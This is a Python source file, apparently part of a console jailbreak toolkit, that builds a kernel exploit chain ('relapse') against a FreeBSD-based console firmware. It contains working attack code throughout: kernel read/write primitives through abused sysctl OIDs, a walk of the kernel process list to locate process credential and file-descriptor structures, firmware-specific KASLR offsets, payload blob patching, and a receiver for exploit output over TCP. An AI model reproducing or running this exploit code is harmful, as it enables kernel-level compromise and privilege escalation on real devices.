    _emit_kread32(p, R_ADDR_TMP, R_CUR_PID)

    p.beq(R_CUR_PID, R_OUR_PID, 'proc_found')

    # Follow p_list.le_next (low 32 bits, reconstruct 64-bit)
    p.add(R_ADDR_TMP, R_CUR_PROC, R_NEXT_OFF)
    _emit_kread32(p, R_ADDR_TMP, R_CUR_PROC)
    p.beq(R_CUR_PROC, R_ZERO, 'proc_not_found')
    p.add(R_CUR_PROC, R_CUR_PROC, R_KADDR_HIGH)

    p.add(R_ATTEMPT, R_ATTEMPT, R_ONE)
    p.blt(R_ATTEMPT, R_MAX_ATTEMPT, 'proc_walk')

    p.label('proc_not_found')
    p.halt()

    p.label('proc_found')
    # Read ucred pointer (low 32 + reconstruct)
    p.add(R_ADDR_TMP, R_CUR_PROC, R_UCRED_OFF)
    _emit_kread32(p, R_ADDR_TMP, R_UCRED_ADDR)
    p.add(R_UCRED_ADDR, R_UCRED_ADDR, R_KADDR_HIGH)

    # Read fd pointer (low 32 + reconstruct)
    p.add(R_ADDR_TMP, R_CUR_PROC, R_FD_OFF)
    _emit_kread32(p, R_ADDR_TMP, R_FD_ADDR)
    p.add(R_FD_ADDR, R_FD_ADDR, R_KADDR_HIGH)


def _emit_set_window_high(p, hi_reg):
    """Set high 32 bits of OID B's arg1 via OID C (__sysctl MIB [9,8])."""
    p.store(R_SYSCTL_VAL, hi_reg)
    p.set(R_ADDR_TMP, 2)
    p.syscall5(R_SYS_SYSCTL, [R_SYSCTL_MIB_C, R_ADDR_TMP, R_ZERO, R_ZERO,
                                R_SYSCTL_VAL], dst_reg=R_DISCARD)


def _emit_kwrite32(p, addr_reg, val_reg):
    """Write 32-bit value to kernel address via sysctl OID A+B.

    1. sysctlbyname("kern.smp.cpus", 0, 0, &addr, 4) → sets OID B arg1 low
    2. sysctlbyname("kern.smp.maxcpus", 0, 0, &val, 4) → writes through window
    """
    p.store(R_SYSCTL_VAL, addr_reg)
    p.callcs(R_SYSCTLBYNAME,
             [R_SYSCTL_NAME, R_ZERO, R_ZERO, R_SYSCTL_VAL, R_FOUR],
             dst_reg=R_DISCARD)
    p.store(R_SYSCTL_VAL, val_reg)
    p.callcs(R_SYSCTLBYNAME,
             [R_SYSCTL_NAME_B, R_ZERO, R_ZERO, R_SYSCTL_VAL, R_FOUR],
             dst_reg=R_DISCARD)


def _emit_kread32(p, addr_reg, dst_reg):
    """Read 32-bit value from kernel address via sysctl OID A+B.

    1. sysctlbyname("kern.smp.cpus", 0, 0, &addr, 4) → set window pointer
    2. sysctlbyname("kern.smp.maxcpus", &buf, &len, 0, 0) → read through window
    """
    p.store(R_SYSCTL_VAL, addr_reg)
    p.callcs(R_SYSCTLBYNAME,
             [R_SYSCTL_NAME, R_ZERO, R_ZERO, R_SYSCTL_VAL, R_FOUR],
             dst_reg=R_DISCARD)
    p.store(R_SYSCTL_BUF, R_ZERO)
    p.store(R_SYSCTL_LENP, R_FOUR)
    p.callcs(R_SYSCTLBYNAME,
             [R_SYSCTL_NAME_B, R_SYSCTL_BUF, R_SYSCTL_LENP, R_ZERO, R_ZERO],
             dst_reg=R_DISCARD)
    p.load(dst_reg, R_SYSCTL_BUF)


def _emit_allproc_walk(p):
    """Phase 3: Walk allproc list to find SceShellCore by PID.

    Prerequisites: R_ALLPROC set (from KASLR), R_OUR_PID set (from getpid).
    For sysctl-based R/W this would use kread helpers; for the emulator
    test, plain LOAD works since we set up fake proc structs in virtual memory.
    """
    # getpid()
    p.call(R_GETPID, [], dst_reg=R_OUR_PID)

    # Load allproc head: first proc pointer
    p.load(R_CUR_PROC, R_ALLPROC)

    p.label('walk')

    # Read cur_proc->p_pid
    p.add(R_ADDR_TMP, R_CUR_PROC, R_PID_OFF)
    p.load(R_CUR_PID, R_ADDR_TMP)

    # Found?
    p.beq(R_CUR_PID, R_OUR_PID, 'found')

    # Follow cur_proc->p_list.le_next
    p.add(R_ADDR_TMP, R_CUR_PROC, R_NEXT_OFF)
    p.load(R_CUR_PROC, R_ADDR_TMP)

    # End of list?
    p.beq(R_CUR_PROC, R_ZERO, 'not_found')

    # Loop
    p.beq(R_ZERO, R_ZERO, 'walk')

    p.label('found')
    p.set(R_FOUND, 1)
    # Read ucred and fd pointers
    p.add(R_ADDR_TMP, R_CUR_PROC, R_UCRED_OFF)
    p.load(R_UCRED_ADDR, R_ADDR_TMP)
    p.add(R_ADDR_TMP, R_CUR_PROC, R_FD_OFF)
    p.load(R_FD_ADDR, R_ADDR_TMP)
    # Skip over not_found handler → fall through to next phase
    p.beq(R_ZERO, R_ZERO, 'walk_done')

    p.label('not_found')
    p.set(R_FOUND, 0)
    p.halt()

    p.label('walk_done')


def build_reg_init(lk_base, n_base, fw, data_addrs, ko=None):
    """Build the register initialization dict.

    Args:
        lk_base:    absolute address of libkernel_sys
        n_base:     absolute address of libSceNet
        fw:         Firmware object (from offsets.py)
        data_addrs: dict {'rtm_buf': abs_addr, 'reply_buf': abs_addr}
        ko:         kernel offsets dict (for KASLR leak offset)

    Returns:
        dict {reg_index: value}
    """
    lk = fw.lk
    sn = fw.sn

    regs = {
        R_SOCKET:       lk_base + lk['socket'],
        R_WRITE:        lk_base + lk['write'],
        R_READ:         lk_base + lk['read'],
        R_CLOSE:        lk_base + lk['close'],
        R_GETPID:       lk_base + lk['getpid'],
        R_PIPE2:        lk_base + lk['pipe2'],
        R_SOCKETPAIR:   lk_base + lk['socketpair'],
        R_SYSCTLBYNAME: lk_base + lk['sysctlbyname'],
        R_SYSCTL:       lk_base + lk['__sysctl'],
        R_AIO_SUBMIT:   lk_base + lk['aio_submit_read'],
        R_AIO_WAIT:     lk_base + lk['aio_multi_wait'],
        R_AIO_POLL:     lk_base + lk['aio_multi_poll'],
        R_AIO_CANCEL:   lk_base + lk['aio_multi_cancel'],
        R_USLEEP:       n_base + sn['plt_usleep'],
        R_MEMCPY:       n_base + sn['plt_memcpy'],
        R_IOCTL:        n_base + sn['plt_ioctl'],

        R_ZERO:         0,
        R_ONE:          1,
        R_AF_ROUTE:     17,   # AF_ROUTE
        R_SOCK_RAW:     3,    # SOCK_RAW
        R_AF_UNIX:      1,    # AF_UNIX
        R_SOCK_STREAM:  1,    # SOCK_STREAM
        R_FOUR:         4,
        R_AIO_EIGHT:    8,
        R_INSN_SIZE:    64,
        R_TEST_VAL:     0x41414141,
        R_MAX_ATTEMPT:  15,
        R_SYS_IOCTL:    54,
        R_SYS_SENDMSG:  0x1C,
        R_KADDR_HIGH:   0xFFFFFFFF00000000,
        # R_LOG_PTR is patched to log_buf addr in patch_blob
        R_SYS_SYSCTL:  0xCA,

        R_RTM_LEN:      RTM_MSG_LEN,
        R_REPLY_SIZE:   REPLY_BUF_SIZE,

        R_PID_OFF:      PROC_P_PID,
        R_NEXT_OFF:     PROC_P_LIST_NEXT,
        R_UCRED_OFF:    PROC_P_UCRED,
        R_FD_OFF:       PROC_P_FD,
    }

    if ko and 'rtmsg2_ret' in ko:
        regs[R_KASLR_OFF] = ko['rtmsg2_ret']

    if data_addrs:
        regs[R_RTM_BUF] = data_addrs['rtm_buf']
        regs[R_REPLY_BUF] = data_addrs['reply_buf']
        regs[R_RET_SLOT_PTR] = data_addrs['reply_buf'] + RET_SLOT

    return regs


# ═══════════════════════════════════════════════════════════════════
# VM integration — called by the generic VM runner (chains/vm.py)
# ═══════════════════════════════════════════════════════════════════

def build_vm_program(vm, lk_base, n_base, fw, ko, conn_fd_loc):
    """Build the full VM program + data sections on a VmBlob.

    This is the only entry point the VM runner needs.  All relapse
    register constants, data layouts, and sysctl strings stay here.

    Args:
        vm:           VmBlob instance (has alloc_data)
        lk_base:      absolute address of libkernel_sys
        n_base:       absolute address of libSceNet
        fw:           Firmware object (offsets.py)
        ko:           kernel offsets dict (allproc, rtmsg2_ret, …)
        conn_fd_loc:  address where the TCP conn_fd is stored

    Returns:
        (prog, reg_init) ready for vm.build(prog, reg_init=reg_init)
    """
    import struct

    from chains.relapse_offsets import RELAPSE_OFFSETS
    from rop import build_rtm_get

    ro = RELAPSE_OFFSETS.get(fw.version)
    ko_dict = dict(ko) if ko else {}

    prog, data_reqs = build_exploit_program(ko_dict, relapse_offsets=ro)

    # ── Allocate data sections on the blob ──
    rtm_data = build_rtm_get()
    while len(rtm_data) % 8:
        rtm_data += b'\x00'

    data_offsets = {}
    for dname, size in data_reqs:
        if dname == 'rtm_buf':
            data_offsets[dname] = vm.alloc_data(rtm_data)
        elif dname == 'sysctl_name':
            data_offsets[dname] = vm.alloc_data(
                b'kern.smp.cpus\x00'.ljust(size, b'\x00'))
        elif dname == 'sysctl_name_b':
            data_offsets[dname] = vm.alloc_data(
                b'kern.smp.maxcpus\x00'.ljust(size, b'\x00'))
        elif dname == 'sysctl_mib':
            data_offsets[dname] = vm.alloc_data(
                struct.pack('<IIIIIIII', 1, 1, 0, 0, 0, 0, 0, 0))
        elif dname == 'sysctl_mib_c':
            oid_c_mib = ro.get('oid_c', {}).get('mib', [9, 8]) if ro else [9, 8]
            data_offsets[dname] = vm.alloc_data(
                struct.pack('<II', oid_c_mib[0], oid_c_mib[1]))
        elif dname == 'timeout_buf':
            data_offsets[dname] = vm.alloc_data(
                struct.pack('<QQ', 1, 0))
        else:
            data_offsets[dname] = vm.alloc_data(b'\x00' * size)

    # ── Write-back epilogue: send results as tagged diag messages ──
    # Final results into log
    vm_print(prog, '\n=== RESULTS ===\nkbase = ')
    vm_print_hex(prog, R_KBASE)
    vm_print(prog, '\npid   = ')
    vm_print_hex(prog, R_OUR_PID)
    vm_print(prog, '\nproc  = ')
    vm_print_hex(prog, R_CUR_PROC)
    vm_print(prog, '\nucred = ')
    vm_print_hex(prog, R_UCRED_ADDR)
    vm_print(prog, '\nfd    = ')
    vm_print_hex(prog, R_FD_ADDR)
    vm_print(prog, '\n')
    vm_flush(prog)
    prog.call(R_CLOSE, [R_CONN_FD], dst_reg=R_DISCARD)
    prog.halt()

    # ── Register init ──
    reg_init = build_reg_init(lk_base, n_base, fw, data_addrs=None, ko=ko_dict)
    reg_init[R_CONN_FD_ADDR] = conn_fd_loc

    # ── Data-section register patches (applied after vm.build) ──
    data_reg_map = {
        'rtm_buf':       R_RTM_BUF,
        'reply_buf':     R_REPLY_BUF,
        'pair_buf':      R_PAIR_BUF,
        'req_buf':       R_REQ_BUF,
        'sink_buf':      R_SINK_BUF,
        'ids_buf':       R_IDS_BUF,
        'states_buf':    R_STATES_BUF,
        'sysctl_buf':    R_SYSCTL_BUF,
        'sysctl_name':   R_SYSCTL_NAME,
        'sysctl_name_b': R_SYSCTL_NAME_B,
        'sysctl_lenp':   R_SYSCTL_LENP,
        'sysctl_val':    R_SYSCTL_VAL,
        'timeout_buf':   R_TIMEOUT_BUF,
        'sysctl_mib':    R_SYSCTL_MIB,
        'sysctl_mib_c':  R_SYSCTL_MIB_C,
        'race_nodes':    R_RACE_NODES,
        'iov_buf':       R_IOV_BUF,
        'msghdr_buf':    R_MSGHDR_BUF,
        'log_buf':       R_LOG_BUF,
    }

    # Store for post-build patching
    prog._vm_data_offsets = data_offsets
    prog._vm_data_reg_map = data_reg_map
    prog._vm_extra_patches = {
        R_RET_SLOT_PTR: ('reply_buf', RET_SLOT),
        R_DATA_BASE:    None,  # sentinel: patched to data_addr
        R_LOG_PTR:      ('log_buf', 0),  # write pointer starts at log_buf
    }

    return prog, reg_init


def patch_blob(blob_bytes, layout, prog):
    """Apply data-section register patches after vm.build().

    Returns patched blob bytes.
    """
    import struct as _struct

    da = layout['data_addr']
    rf_off = layout['regfile_addr'] - layout['blob_base']
    blob_mut = bytearray(blob_bytes)

    data_offsets = prog._vm_data_offsets
    data_reg_map = prog._vm_data_reg_map
    extra = prog._vm_extra_patches

    for dname, reg in data_reg_map.items():
        if dname in data_offsets:
            _struct.pack_into('<Q', blob_mut, rf_off + reg * 8,
                              da + data_offsets[dname])

    for reg, spec in extra.items():
        if spec is None:
            _struct.pack_into('<Q', blob_mut, rf_off + reg * 8, da)
        else:
            dname, offset = spec
            _struct.pack_into('<Q', blob_mut, rf_off + reg * 8,
                              da + data_offsets[dname] + offset)

    return bytes(blob_mut)


def recv_vm_output(conn, timeout=120, tag='relapse'):
    """Read VM log output: ASCII text with \\xff-prefixed hex values.

    Prints decoded output as it arrives (like stdout).
    The VM writes qword-aligned data — null bytes are trimmed.
    \\xff marks the next 8 bytes as a qword to print as 0x<hex>.
    """
    import struct as _struct

    conn.settimeout(timeout)
    buf = b''

    while True:
        try:
            chunk = conn.recv(4096)
        except (TimeoutError, OSError):
            break
        if not chunk:
            break
        buf += chunk

        # Decode and print as much as possible
        while buf:
            marker = buf.find(b'\xff')
            if marker == -1:
                # All text — print it (strip null padding from qword alignment)
                text = buf.replace(b'\x00', b'').decode('ascii', errors='replace')
                if text:
                    print(f'[{tag}] {text}', end='', flush=True)
                buf = b''
            elif marker > 0:
                # Text before marker
                text = buf[:marker].replace(b'\x00', b'').decode('ascii', errors='replace')
                if text:
                    print(f'[{tag}] {text}', end='', flush=True)
                buf = buf[marker:]
            else:
                # buf[0] == 0xFF — need 9 bytes (1 marker + 8 value)
                if len(buf) < 16:  # qword-aligned: 8 (marker padded) + 8 (value)
                    break
                val = _struct.unpack_from('<Q', buf, 8)[0]
                print(f'0x{val:x}', end='', flush=True)
                buf = buf[16:]

    if buf:
        text = buf.replace(b'\x00', b'\x00').decode('ascii', errors='replace')
        if text.strip('\x00'):
            print(f'[{tag}] {text}', end='', flush=True)
    print()  # final newline


if __name__ == '__main__':
    import sys
    sys.path.insert(0, '.')
    from chains.relapse_offsets import RELAPSE_OFFSETS

    ko = {'allproc': 0x3575e00, 'rtmsg2_ret': 0xad8790}
    ro = RELAPSE_OFFSETS.get('13.20')
    p, reqs = build_exploit_program(ko, relapse_offsets=ro)
    p.halt()
    prog = p.build()
    data = sum(sz for _, sz in reqs)
    print(f'PASS — {p.count} instructions, {len(prog)} bytes, {data} bytes data')
